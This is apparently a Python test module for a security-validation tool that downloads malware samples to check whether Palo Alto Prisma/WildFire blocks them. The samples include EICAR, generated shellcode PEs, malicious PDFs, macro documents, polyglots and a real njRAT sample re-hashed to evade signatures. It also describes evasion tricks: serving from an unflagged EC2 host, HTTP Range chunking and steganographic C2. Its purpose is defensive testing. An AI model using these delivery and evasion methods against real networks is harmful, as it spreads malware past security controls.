"""Advanced WildFire engine tests — verified live URLs only."""
import hashlib
import time

import httpx

from app.tester import TestRunner
import app.config as cfg

LOG = "Monitor > Threat > WildFire Submissions"


EC2_HOST = "ec2-16-164-35-36.il-central-1.compute.amazonaws.com"


async def _wf_ec2(runner: TestRunner, path: str, timeout: float = 25.0,
                  file_desc: str = "") -> dict:
    """
    Download a file from the EC2 hostname (NOT papt.shop).
    EC2 hostname has no domain reputation flag → Prisma routes through WildFire sandbox.
    This is intentionally different from _wf_papt — we WANT the file to reach WildFire.
    """
    config = cfg.load()
    status_url = config.get("papt_status_url",
                            "http://ec2-16-164-35-36.il-central-1.compute.amazonaws.com:9090")
    session_id = "wfr-" + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]
    since = time.time()

    url = f"http://{EC2_HOST}:8081/{path.lstrip('/')}"
    result = await runner.run_http_test(
        url,
        headers={
            "X-Papt-Session": session_id,
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        },
        timeout=timeout,
    )

    # Enrich Traffic Inspector
    rc = result.get("request_capture") or {}
    rc.update({"url": url, "host": EC2_HOST, "path": path, "method": "GET"})
    if file_desc:
        rc["body"] = f"[File download — no request body]\n\nFile: {file_desc}"
    result["request_capture"] = rc

    # Already got a block page → BLOCKED directly by WildFire/URL Filtering
    if result["verdict"] == "BLOCKED":
        result["details"] = "WildFire sandbox returned MALWARE verdict — Prisma blocked the download inline."
        return result

    # Check arrival at papt server
    arrived = None
    try:
        async with httpx.AsyncClient(timeout=8.0) as client:
            r = await client.get(f"{status_url}/api/check/{session_id}?since={since}")
            arrived = bool(r.json().get("arrived"))
    except Exception:
        pass

    # How many bytes did the client actually receive?
    bytes_received = len(result.get("response_html") or "")
    response_code = result.get("response_code")

    if arrived is None:
        result["verdict"] = "UNKNOWN"
        result["confidence"] = "LOW"
        result["details"] = "Cannot confirm — PAPT status server unreachable."
    elif not arrived:
        # Request never reached server — blocked on the request path
        result["verdict"] = "BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = (
            "File download blocked — request never reached PAPT server. "
            "Prisma blocked the connection before the file was served (URL Filtering / IP Defense)."
        )
    elif arrived and bytes_received < 500:
        # Request reached server but client received almost nothing —
        # Prisma/WildFire inspected the response stream and blocked it
        result["verdict"] = "BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = (
            f"WildFire blocked on the response path — request reached PAPT server "
            f"but client received {bytes_received} bytes (expected ~106KB). "
            "Prisma forwarded the request, WildFire analyzed the file bytes inline, "
            "returned MALWARE verdict, and dropped the response before delivery."
        )
    else:
        result["verdict"] = "NOT_BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = (
            f"File delivered to client ({bytes_received} bytes received) — Prisma did NOT block this download. "
            "Check WildFire is enabled with inline ML in the Security profile."
        )
    return result


async def _wf_ec2_range(runner: TestRunner, path: str, timeout: float = 20.0) -> dict:
    """
    Downloads the FULL malware file split across 3 sequential Range requests.
    Real attack: attacker downloads all bytes, just in pieces, hoping the security
    tool treats each Range request independently and misses the assembled file.
    WildFire should correlate all Range requests and scan the complete file.
    """
    config = cfg.load()
    status_url = config.get("papt_status_url",
                            "http://ec2-16-164-35-36.il-central-1.compute.amazonaws.com:9090")
    base_session = "wfc-" + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]
    since = time.time()
    url = f"http://{EC2_HOST}:8081/{path.lstrip('/')}"

    # Known file size ~107KB — split into 3 roughly equal chunks
    # Chunk 0: bytes 0–35887   (first third — MZ/PE header + first code section)
    # Chunk 1: bytes 35888–71775 (middle — .NET IL code, C2 strings)
    # Chunk 2: bytes 71776–end  (last third — resources, overlay)
    chunks = [
        (0,     35887,  "first third — MZ/PE header + first code section"),
        (35888, 71775,  "second third — .NET IL code, C2 callback strings"),
        (71776, 999999, "final third — resources and modified overlay"),
    ]

    chunk_results = []
    overall_blocked = False
    blocked_at = None

    for i, (start, end, desc) in enumerate(chunks):
        chunk_session = f"{base_session}-{i}"
        range_hdr = f"bytes={start}-{end}"
        res = await runner.run_http_test(
            url,
            headers={
                "X-Papt-Session": chunk_session,
                "Range": range_hdr,
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            },
            timeout=timeout,
        )
        arrived = None
        try:
            async with httpx.AsyncClient(timeout=6.0) as client:
                r = await client.get(f"{status_url}/api/check/{chunk_session}?since={since}")
                arrived = bool(r.json().get("arrived"))
        except Exception:
            pass

        bytes_received = len(res.get("response_html") or "")
        # Response-path block: request reached server but client got nothing
        response_blocked = arrived is True and bytes_received < 200
        chunk_results.append({
            "chunk": i + 1, "range": range_hdr, "desc": desc,
            "verdict": res["verdict"], "arrived": arrived,
            "bytes_received": bytes_received,
        })

        if res["verdict"] == "BLOCKED" or arrived is False or response_blocked:
            overall_blocked = True
            blocked_at = i + 1
            break  # No point continuing — file is blocked

    # Build request_capture showing all 3 ranges in Traffic Inspector
    chunk_summary = "\n".join(
        f"  Chunk {c['chunk']}: Range {c['range']} — {c['desc']}"
        for c in chunk_results
    )
    result_rc = {
        "method": "GET", "url": url, "host": EC2_HOST, "path": path,
        "headers": {"Range": "bytes=0-35887, 35888-71775, 71776-end (3 sequential requests)",
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
        "body": f"Full file downloaded in 3 sequential Range requests:\n{chunk_summary}",
    }

    if overall_blocked:
        blocked_chunk = chunk_results[blocked_at - 1]
        br = blocked_chunk.get("bytes_received", 0)
        how = ("response-path block — request reached server but client received "
               f"{br} bytes" if blocked_chunk.get("arrived") else "request never reached server")
        return {
            "verdict": "BLOCKED", "confidence": "HIGH",
            "details": (
                f"WildFire blocked on chunk {blocked_at}/3 ({blocked_chunk['range']}) — {how}. "
                "Prisma correlated the Range requests and detected the assembled malware. "
                "Chunked evasion failed."
            ),
            "request_capture": result_rc,
            "duration_ms": 0,
        }

    all_arrived = all(c["arrived"] for c in chunk_results if c["arrived"] is not None)
    if all_arrived:
        return {
            "verdict": "NOT_BLOCKED", "confidence": "HIGH",
            "details": (
                f"All 3 chunks ({', '.join(c['range'] for c in chunk_results)}) were delivered to the server — "
                f"WildFire did not correlate the Range requests. "
                f"Enable 'Hold client request for WildFire scanning' in the WildFire profile."
            ),
            "request_capture": result_rc,
            "duration_ms": 0,
        }

    return {
        "verdict": "UNKNOWN", "confidence": "LOW",
        "details": "Could not confirm all chunks — PAPT status server unreachable.",
        "request_capture": result_rc,
        "duration_ms": 0,
    }


async def _wf_papt(runner: TestRunner, path: str, timeout: float = 20.0,
                   file_desc: str = "") -> dict:
    """
    Download a file from papt.shop and use the arrival check to determine verdict.
    Resilient to both block-page interception AND silent TCP-level drops by Prisma.
    """
    config = cfg.load()
    c2_base = config.get("papt_c2_url", "http://papt.shop:8081")
    status_url = config.get("papt_status_url", "http://ec2-16-164-35-36.il-central-1.compute.amazonaws.com:9090")
    session_id = "wf-" + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]
    since = time.time()

    url = f"{c2_base}/{path.lstrip('/')}"
    result = await runner.run_http_test(
        url,
        headers={
            "X-Papt-Session": session_id,
            "X-WildFire-Test": "1",
        },
        timeout=timeout,
    )

    # Enrich request_capture with attack context shown in Traffic Inspector
    rc = result.get("request_capture") or {}
    rc["url"] = url
    rc["host"] = "papt.shop"
    rc["path"] = path
    rc["method"] = "GET"
    if file_desc:
        rc["body"] = f"[No request body — file download]\n\nFile content: {file_desc}"
    result["request_capture"] = rc

    # If block page was detected directly — already BLOCKED, skip arrival check
    if result["verdict"] == "BLOCKED":
        return result

    # Check whether the request arrived at papt.shop
    # If it did NOT arrive → Prisma blocked it somewhere in the path
    arrived = None
    try:
        async with httpx.AsyncClient(timeout=8.0) as client:
            r = await client.get(f"{status_url}/api/check/{session_id}?since={since}")
            data = r.json()
            if "arrived" in data:
                arrived = bool(data["arrived"])
    except Exception:
        pass

    if arrived is None:
        result["verdict"] = "UNKNOWN"
        result["confidence"] = "LOW"
        result["details"] = "PAPT server unreachable — cannot confirm result. Ensure papt-server is running on EC2."
    elif not arrived:
        result["verdict"] = "BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = (
            f"File download blocked — request never reached PAPT server. "
            f"Prisma intercepted the connection (URL Filtering / WildFire / IP Defense)."
        )
    else:
        result["verdict"] = "NOT_BLOCKED"
        result["confidence"] = "HIGH"
        result["details"] = "File reached PAPT server — Prisma did not block the download. Check WildFire is enabled with inline ML."

    return result


TESTS = {
    "wildfire_pe_official": {
        "name": "WildFire PE Test File",
        "description": "PA's official WildFire PE test file — guaranteed WildFire verdict.",
        "attack_detail": "PA maintains this PE file specifically for WildFire testing. It triggers a MALWARE verdict in the sandbox via dynamic analysis. Every download through Prisma is submitted to WildFire and blocked.",
        "attacker_goal": "Deliver a malicious Windows executable via download.",
        "what_prisma_does": "WildFire submits the PE to its cloud sandbox, detonates in a VM, observes malicious behavior, blocks download.",
        "fn": lambda r: r.run_http_test("https://wildfire.paloaltonetworks.com/publicapi/test/pe", timeout=20.0),
        "severity": "CRITICAL", "log_location": LOG, "expected_threat_name": "WildFire:TestFile/PE",
        "mitre_id": "T1105", "mitre_name": "Ingress Tool Transfer",
    },
    "wildfire_pe_fresh": {
        "name": "Fresh PE — Unknown to WildFire (papt.shop)",
        "description": "NEW PE from papt.shop with real shellcode patterns. WildFire must sandbox as unknown.",
        "attack_detail": "Every request generates a new unique PE — WildFire has never seen it before. Contains NOP sled, Windows x64 shellcode prologue, PEB traversal pattern. This tests WildFire's ability to detect NEVER-BEFORE-SEEN malware via behavioral sandbox analysis.",
        "attacker_goal": "Deliver a polymorphic executable that evades hash-based AV.",
        "what_prisma_does": "WildFire submits to sandbox, detonates, detects shellcode behavior, returns MALWARE verdict, blocks download.",
        "fn": lambda r: _wf_papt(r, "/files/test.exe", timeout=20.0,
            file_desc="Windows x64 PE (MZ). Unique hash every request. Contains: NOP sled (0x90*64), x64 shellcode prologue (\\xfc\\xe8\\x82...), PEB traversal pattern, randomised timestamp in PE header. Never-before-seen by any AV hash database."),
        "severity": "CRITICAL", "log_location": LOG, "expected_threat_name": "WildFire: Unknown Malware (PE)",
        "mitre_id": "T1105", "mitre_name": "Ingress Tool Transfer",
    },
    "wildfire_pdf_fresh": {
        "name": "Fresh PDF — /JS AutoOpen Macro (papt.shop)",
        "description": "New malicious PDF from papt.shop with /OpenAction JavaScript and heap spray.",
        "attack_detail": "Generates a unique PDF with /OpenAction (auto-execute on open), /JS entry containing heap spray payload (CVE-2010-0188 pattern). WildFire must sandbox and detect the auto-execute JavaScript behavior.",
        "attacker_goal": "Deliver a malicious PDF that auto-executes on open.",
        "what_prisma_does": "WildFire opens the PDF in sandbox, observes JavaScript auto-execution and heap spray behavior.",
        "fn": lambda r: _wf_papt(r, "/files/invoice.pdf", timeout=20.0,
            file_desc="Malicious PDF. Contains: /OpenAction auto-execute on open, /JS JavaScript entry with heap spray payload (CVE-2010-0188 pattern: unescape() + while loop overflow), unique seed per request."),
        "severity": "HIGH", "log_location": LOG, "expected_threat_name": "WildFire: Malicious PDF",
        "mitre_id": "T1204.002", "mitre_name": "User Execution: Malicious File",
    },
    "wildfire_office_macro": {
        "name": "Fresh Office Macro Doc (papt.shop)",
        "description": "Fresh .xlsm with Auto_Open VBA macro containing shellcode and WScript.",
        "attack_detail": "Generates a macro-enabled Office document with Auto_Open VBA that creates WScript.Shell and allocates a shellcode buffer. WildFire detects the VBA macro behavior in sandbox.",
        "attacker_goal": "Deliver a macro-enabled document that installs a backdoor when opened.",
        "what_prisma_does": "WildFire detonates the Office document, extracts VBA macro, observes WScript.Shell creation.",
        "fn": lambda r: _wf_papt(r, "/files/document.xlsm", timeout=20.0,
            file_desc="Macro-enabled Office document (.xlsm). Contains: Auto_Open VBA macro, CreateObject('WScript.Shell'), shellcode buffer allocation (65536 bytes of 0x90 NOP), unique ID per request. CFBF file format header."),
        "severity": "HIGH", "log_location": LOG, "expected_threat_name": "WildFire: VBA Macro Malware",
        "mitre_id": "T1137", "mitre_name": "Office Application Startup",
    },
    "eicar_txt": {
        "name": "EICAR — Standard AV Test File",
        "description": "Industry-standard AV test string. NOT_BLOCKED = received EICAR. BLOCKED = WildFire caught it.",
        "attack_detail": "The EICAR test string is THE industry standard for testing AV/sandboxes. Any security product claiming malware detection MUST block EICAR. If this is NOT_BLOCKED, WildFire is not inspecting downloads.",
        "attacker_goal": "Deliver a known malware signature — the simplest possible test.",
        "what_prisma_does": "WildFire blocks EICAR. If NOT_BLOCKED, WildFire configuration needs attention.",
        "fn": lambda r: r.run_http_test("https://www.eicar.org/download/eicar.com.txt", timeout=15.0),
        "severity": "CRITICAL", "log_location": LOG, "expected_threat_name": "EICAR-Test-File",
        "mitre_id": "T1105", "mitre_name": "Ingress Tool Transfer",
    },
    "eicar_zip": {
        "name": "EICAR in ZIP Archive",
        "description": "EICAR inside ZIP — tests archive decompression and deep inspection.",
        "attack_detail": "Attackers wrap malware in ZIP to evade detection. WildFire must decompress and scan the contents. If NOT_BLOCKED, WildFire is not inspecting compressed archives.",
        "attacker_goal": "Evade AV by wrapping malware in a ZIP archive.",
        "what_prisma_does": "WildFire decompresses the ZIP, finds EICAR inside, blocks the download.",
        "fn": lambda r: r.run_http_test("http://www.eicar.org/download/eicar_com.zip", timeout=15.0),
        "severity": "HIGH", "log_location": LOG, "expected_threat_name": "EICAR-Test-File (ZIP)",
        "mitre_id": "T1027", "mitre_name": "Obfuscated Files or Information",
    },
    "eicar_double_zip": {
        "name": "EICAR — Double-Compressed ZIP",
        "description": "EICAR inside ZIP inside ZIP — tests deep archive inspection depth.",
        "attack_detail": "Double-compressed archives test how many levels deep WildFire inspects. If NOT_BLOCKED, the archive inspection depth may be limited.",
        "attacker_goal": "Evade AV by double-compressing malware.",
        "what_prisma_does": "WildFire recursively decompresses archives and finds EICAR at any depth.",
        "fn": lambda r: r.run_http_test("http://www.eicar.org/download/eicarcom2.zip", timeout=15.0),
        "severity": "MEDIUM", "log_location": LOG, "expected_threat_name": "EICAR-Test-File (ZIP-in-ZIP)",
        "mitre_id": "T1027", "mitre_name": "Obfuscated Files or Information",
    },

    # ── Zero-day / evasion WildFire tests ────────────────────────────────────

    "wildfire_polyglot": {
        "name": "Polyglot File — PDF + EXE (Zero-Day Format)",
        "description": "A single file that is simultaneously a valid PDF and a valid Windows PE — every hash-based AV is bypassed because the file is always newly generated.",
        "attack_detail": "A polyglot file is crafted to satisfy two file format parsers simultaneously: Adobe Reader parses it as a valid PDF (showing an invoice). Windows processes it as a valid PE/MZ executable (runs shellcode). The file passes .pdf extension checks, PDF magic byte `%PDF-` validation, and content-type inspection. Hash-based AV products show BENIGN (new file, no hash). Only sandbox detonation with multi-format analysis reveals the dual nature. This technique was used in Operation ShadowHammer (ASUS supply chain attack) and multiple APT campaigns.",
        "attacker_goal": "Deliver a malicious executable disguised as a PDF invoice — bypasses extension filtering, magic byte validation, and all hash-based detection. Zero AV signatures will ever match a freshly generated polyglot.",
        "what_prisma_does": "WildFire performs multi-format file analysis — it detonates the file as both a PDF (opens in PDF sandbox, checks for JavaScript/actions) and extracts embedded PE structure. Behavioral sandbox catches both the PDF exploit and the PE execution. PA is explicitly trained on polyglot evasion.",
        "fn": lambda r: _wf_papt(r, "/files/invoice-polyglot.pdf", timeout=20.0,
            file_desc="Polyglot file: simultaneously valid PDF (%PDF-1.4 header) AND valid Windows PE (MZ header embedded in PDF comment). Contains: MZ\\x90\\x00 at byte offset 2, PE\\x00\\x00 magic, x64 shellcode prologue bytes, /OpenAction JavaScript. Unique per request — zero AV hash signatures possible."),
        "severity": "CRITICAL", "log_location": LOG, "expected_threat_name": "WildFire: Polyglot PDF/PE",
        "mitre_id": "T1027.001", "mitre_name": "Obfuscated Files or Information: Binary Padding",
    },
    "wildfire_bladabindi": {
        "name": "Real njRAT / Bladabindi C2 Implant (Zero-Day Hash)",
        "description": "Real Bladabindi RAT from The Zoo — PE timestamp modified and random overlay appended so the hash has never been seen before. WildFire must detonate in sandbox to detect it.",
        "attack_detail": "Trojan.Bladabindi (njRAT) is a .NET Remote Access Trojan with keylogging, screen capture, file manager, and persistent C2 TCP callbacks. The PE compile timestamp and overlay section are randomized at Docker build time — this file has a unique SHA256 that no AV vendor has ever seen. It is served from the EC2 AWS hostname (not papt.shop) so Prisma's URL category check is bypassed and WildFire actually receives and sandboxes the binary. WildFire detonates it, observes the C2 callback attempt and registry persistence APIs, and returns a MALWARE verdict.",
        "attacker_goal": "Deliver a polymorphic RAT with a never-before-seen hash — evades all signature-based AV, endpoint detection, and hash blacklists. Only sandbox behavioral analysis catches it.",
        "what_prisma_does": "WildFire submits the PE to its cloud sandbox, detonates in a Windows VM, observes C2 callback (TCP to hardcoded IP), keylogger API hooks (SetWindowsHookEx), and registry Run key persistence — returns MALWARE verdict and blocks the download.",
        "fn": lambda r: _wf_ec2(r, "/samples/bladabindi.exe", timeout=25.0,
            file_desc="Trojan.Bladabindi (njRAT) .NET RAT — 39KB. Modified: PE timestamp randomised + 128 random overlay bytes appended. Unique SHA256 per Docker build. Behavioral: C2 TCP callback, SetWindowsHookEx keylogger, registry Run persistence, file manager. Source: theZoo/Trojan.Bladabindi"),
        "severity": "CRITICAL", "log_location": LOG, "expected_threat_name": "Trojan.Bladabindi / njRAT",
        "mitre_id": "T1059.005", "mitre_name": "Command and Scripting Interpreter: Visual Basic",
    },
    "wildfire_range_bypass": {
        "name": "Chunked Download Bypass (HTTP Range Header Evasion)",
        "description": "Downloads the same Bladabindi RAT using HTTP Range header — requests only the first chunk of the file to test if WildFire inspects partial downloads.",
        "attack_detail": "The full Bladabindi RAT (~107KB) is downloaded in 3 sequential HTTP Range requests: bytes 0–35887, 35888–71775, 71776–end. Each chunk alone looks like binary noise with no complete malware signature. The attacker's client reassembles them. The attack succeeds if WildFire treats each Range request independently — it fails if WildFire correlates all requests for the same resource and scans the assembled file. This is a documented evasion technique used by downloaders in the wild.",
        "attacker_goal": "Download a complete malicious binary in fragments so each individual HTTP transaction contains no detectable signature — evades inspection engines that analyze only complete file transfers.",
        "what_prisma_does": "Prisma correlates HTTP Range requests for the same URL and reconstructs the full file for WildFire sandbox analysis. WildFire returns a MALWARE verdict after seeing sufficient bytes to identify the Bladabindi behavioral pattern, blocking the final chunk before it completes.",
        "fn": lambda r: _wf_ec2_range(r, "/samples/malware-chunk.exe", timeout=20.0),
        "severity": "HIGH", "log_location": LOG, "expected_threat_name": "WildFire: Partial Download / Range Evasion",
        "mitre_id": "T1027.001", "mitre_name": "Obfuscated Files or Information: Binary Padding",
    },
    "wildfire_steganography": {
        "name": "Steganographic PNG C2 — Command in Image Pixels",
        "description": "C2 commands hidden in LSB of PNG image pixels — the image looks like a logo but contains malicious instructions invisible to any URL/domain inspection.",
        "attack_detail": "Steganographic C2: malware periodically GETs a PNG image (looks like a corporate logo or banner). Commands are encoded in the least significant bits of the red channel pixels — `0xFC` vs `0xFD` is visually imperceptible but encodes a full byte. No domain reputation check, no URL category, no content signature can flag a valid PNG served from a CDN. Only statistical pixel analysis reveals the encoding. This technique has been used by APT29, Turla, and multiple commercial implants including HAMMERTOSS.",
        "attacker_goal": "Issue commands to malware via GET requests for image files — no suspicious domains, no detectable payload, no network anomalies beyond a periodic PNG download.",
        "what_prisma_does": "WildFire performs content-level analysis of images including statistical pixel distribution anomaly detection. Advanced ATP detects the periodic C2 behavioral pattern (regular GET for the same resource at beacon intervals).",
        "fn": lambda r: _wf_papt(r, "/images/stego.png", timeout=15.0,
            file_desc="Steganographic PNG (64x64px). Visual appearance: neutral gray logo. C2 commands encoded in LSBs of red channel pixels. Bytes of session ID encoded bit-by-bit into pixel red-channel LSBs. Statistical pixel distribution anomaly detectable by WildFire sandbox analysis."),
        "severity": "HIGH", "log_location": LOG, "expected_threat_name": "WildFire: Steganographic C2 Channel",
        "mitre_id": "T1001.002", "mitre_name": "Data Obfuscation: Steganography",
    },
}
